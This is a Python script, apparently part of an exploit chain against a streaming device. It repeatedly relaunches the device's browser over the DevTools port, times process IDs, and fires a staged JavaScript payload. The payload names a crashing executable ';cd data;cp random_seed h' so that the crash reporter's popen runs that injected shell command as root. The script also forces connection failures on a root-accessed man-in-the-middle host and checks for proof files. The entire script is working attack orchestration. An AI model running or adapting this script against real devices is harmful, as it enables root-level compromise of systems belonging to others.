#!/usr/bin/env python3
"""Alignment loop: relaunch, measure (P,G) cheaply, and when P==G immediately
execveat the staged payload (exploit_execveat_h.js) so the crashing exe basename
';cd data;cp random_seed h' drives live_crash_reporter's popen as root."""
import subprocess, re, json, time, sys
IP='192.168.9.96'
def run(cmd,t=40):
    try: return subprocess.run(cmd,shell=True,capture_output=True,text=True,timeout=t).stdout
    except subprocess.TimeoutExpired: return ''
def cdp_ok(): return run("curl -s -m 2 http://%s:9222/json"%IP,3).strip().startswith('[')
def procs(n=3):
    for _ in range(n):
        out=run("timeout 12 node /tmp/getprocessinfo.mjs",13)
        try: return json.loads(out.strip().splitlines()[-1])
        except Exception: time.sleep(0.2)
    return None
def busy(ms=900):
    run('timeout 25 node /tmp/cdp_eval.mjs "(function(){var t=Date.now(),s=0;while(Date.now()-t<%d){s+=Math.sqrt(s+1)}return s})()"'%ms,26)
def pidtid(n=20):
    for _ in range(n):
        out=run('timeout 12 node /tmp/cdp_eval.mjs "$(cat /tmp/exploit_pidtid.js)"',13)
        m=re.search(r'ret=(\d+)',out)
        if m: return int(m.group(1))
        time.sleep(0.3)
    return None
def measure():
    s1=procs()
    if not s1: return None
    busy(); r=pidtid(); s2=procs() or []
    ours=None;best=0
    for a in s2:
        o=[x for x in s1 if x['id']==a['id']]
        d=a['cpuTime']-(o[0]['cpuTime'] if o else 0)
        if a['type']=='renderer' and d>best and d>0.35: best=d; ours=a['id']
    P=(r>>16) if r else None
    return {'P':P,'G':ours,'gap':((P-ours)%4096) if (P and ours) else None,'cpu':round(best,2)}
def relaunch():
    run('timeout 30 python3 /tmp/cast_relaunch.py >/dev/null 2>&1',32)
    for _ in range(24):
        time.sleep(0.7)
        if cdp_ok(): return True
    return False
def recover():
    """full :9222 recovery: connectivity edge + STOP/LAUNCH"""
    print('  recovering 9222...',flush=True)
    run('''ssh -o BatchMode=yes -o ConnectTimeout=8 root@192.168.9.72 "L=/home/tkiethuynh/mitm/mitm.log; n0=\\$(grep -c FAIL_CONN \\$L); touch /home/tkiethuynh/mitm/fail_conn; for i in \\$(seq 1 20); do sleep 2; n=\\$(grep -c FAIL_CONN \\$L); [ \\$((n-n0)) -ge 4 ] && break; done; sleep 2; rm -f /home/tkiethuynh/mitm/fail_conn" >/dev/null 2>&1''',60)
    return relaunch()
def check_proof():
    out=run("timeout 18 node /tmp/list_dir2.mjs 'file:///data/' 1500 noback",19)
    try:
        d=json.loads(out.strip().splitlines()[-1]); return [n for n in d['names'] if 'pid-' in n or n=='random_seed']
    except Exception: return []
def fire():
    out=run('timeout 25 node /tmp/cdp_eval.mjs "$(cat /home/ubuntu/ws/HackoogleMini/work/wip-2026-12-21/exploit_execveat_h.js)"',26)
    return out.strip()[-200:]
if __name__=='__main__':
    budget=float(sys.argv[1]) if len(sys.argv)>1 else 3600
    t_end=time.time()+budget
    best=None
    if not cdp_ok():
        if not recover(): print('cannot recover cdp'); sys.exit(1)
    cycles=0
    while time.time()<t_end:
        cycles+=1
        if not cdp_ok():
            if not recover(): print('lost cdp at cycle',cycles); sys.exit(1)
        m=measure()
        if not m or m.get('gap') is None:
            print('measure failed',m,flush=True)
            if not relaunch(): recover()
            continue
        gap=m['gap']
        print('c%d P=%s G=%s gap=%s'%(cycles,m['P'],m['G'],gap),flush=True)
        if gap==0:
            print('*** ALIGNED gap=0 -> FIRING ***',flush=True)
            r=fire(); print('fire ret:',r,flush=True)
            time.sleep(4)
            if not cdp_ok():
                print('cdp closed after fire (expected). recovering...',flush=True)
                recover()
            print('proof files in /data:',check_proof(),flush=True)
            json.dump({'m':m,'ret':r},open('/tmp/hit.json','w'))
            sys.exit(0)
        if gap<=8:
            print('  near-miss gap=%d, relaunching (may skip)'%gap,flush=True)
        if not relaunch():
            if not recover(): print('relaunch lost'); sys.exit(1)
    print('budget exhausted, cycles',cycles)
